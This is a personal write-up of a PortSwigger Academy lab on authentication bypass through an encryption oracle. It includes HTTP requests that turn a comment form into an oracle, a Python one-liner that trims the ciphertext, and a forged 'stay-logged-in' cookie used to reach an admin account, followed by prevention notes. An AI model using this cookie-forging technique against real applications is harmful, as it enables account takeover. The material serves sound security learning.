# Lab 11 — Authentication bypass via encryption oracle

![Status](https://img.shields.io/badge/Status-Solved-2ea44f?style=flat-square)
![Platform](https://img.shields.io/badge/Platform-PortSwigger%20Academy-ff6633?style=flat-square)
![Category](https://img.shields.io/badge/Category-Business%20Logic-0d9488?style=flat-square)
![Difficulty](https://img.shields.io/badge/Difficulty-Practitioner-d29922?style=flat-square)

[Italiano](../../business-logic/11-authentication-bypass-via-encryption-oracle.md) · **English** · [Module index](README.md) · [Main index](../../README.en.md) · [Cheatsheet](../cheatsheets/)

| Field | Detail |
| :--- | :--- |
| **Status** | Solved (with video walkthrough) |
| **Difficulty** | Practitioner |
| **Time spent** | — |
| **Session note** | Solved following Rana Khalil's video due to missing block-cipher/padding fundamentals. Not reproducible solo right now, and I will not invest extra time given the low ROI for 2027 B2B SaaS/AI VDPs. Key takeaway kept: spotting at a glance when two separate values are encrypted with the same scheme. |
| **Tool** | Burp Suite Community (`Repeater`, `Decoder`) + Python 3 |
| **Class** | Encryption Oracle / Block Cipher Reuse (Business Logic) |

## 📌 Summary

The application reuses the same key and block cipher for both the
authentication cookie (`stay-logged-in`) and the notification
banner cookie (`notification`). Submitting a crafted email in the
comment form turns the app into an encryption oracle; stripping the
raw prefix bytes lets us forge a valid `stay-logged-in` cookie.

Closed via Rana Khalil's walkthrough: I currently lack the applied
crypto basics to redo it solo and will not spend more time on it,
as this exact bug is rare on modern SaaS (opaque server-side
sessions, signed JWTs, or AES-GCM). The useful skill retained is
recognizing at a glance when two opaque tokens share the same
encryption format.

## 🔍 Mechanism & Attack

* **Observation:** After `URL-decode` and `Base64-decode`, both
  `notification` and `stay-logged-in` are opaque multiples of 16
  bytes with no integrity signature. The notification header
  reflects decrypted text prefixed by `Invalid email address: `
  (23 bytes).
* **Setup:** `Intercept OFF`, sign in with `Stay logged in`, submit
  a comment with an invalid email padded with 9 bytes (`xxxxxxxxx`)
  to align `administrator:<timestamp>` on a 32-byte boundary (two
  16-byte blocks).

```http
# 1. Encryption oracle (POST /post/comment -> Set-Cookie: notification)
POST /post/comment HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded

csrf=<csrf-token>&postId=10&comment=test&name=test&email=xxxxxxxxxadministrator:<timestamp>

# 2. Strip first 32 raw bytes (NOT from the Base64 string)
# python3 -c 'import urllib.parse, base64;
# raw = base64.b64decode(urllib.parse.unquote("<notification-cookie>"));
# print(urllib.parse.quote(base64.b64encode(raw[32:]).decode(), safe=""))'

# 3. Swap authentication cookie and drop session
GET /my-account HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: stay-logged-in=<forged-stay-logged-in>
```

## 🔧 Prevention & VDP Notes

* **Prevention:** Use authenticated encryption (e.g., AES-GCM) or
  HMAC, isolate keys per feature, and prefer opaque server-side
  sessions.
* **VDP note:** Avoid burning time on manual AES block cutting; on
  real targets, quickly check in `Decoder` whether tokens across
  different features share a format and distinguish encoding,
  encryption, and signing.
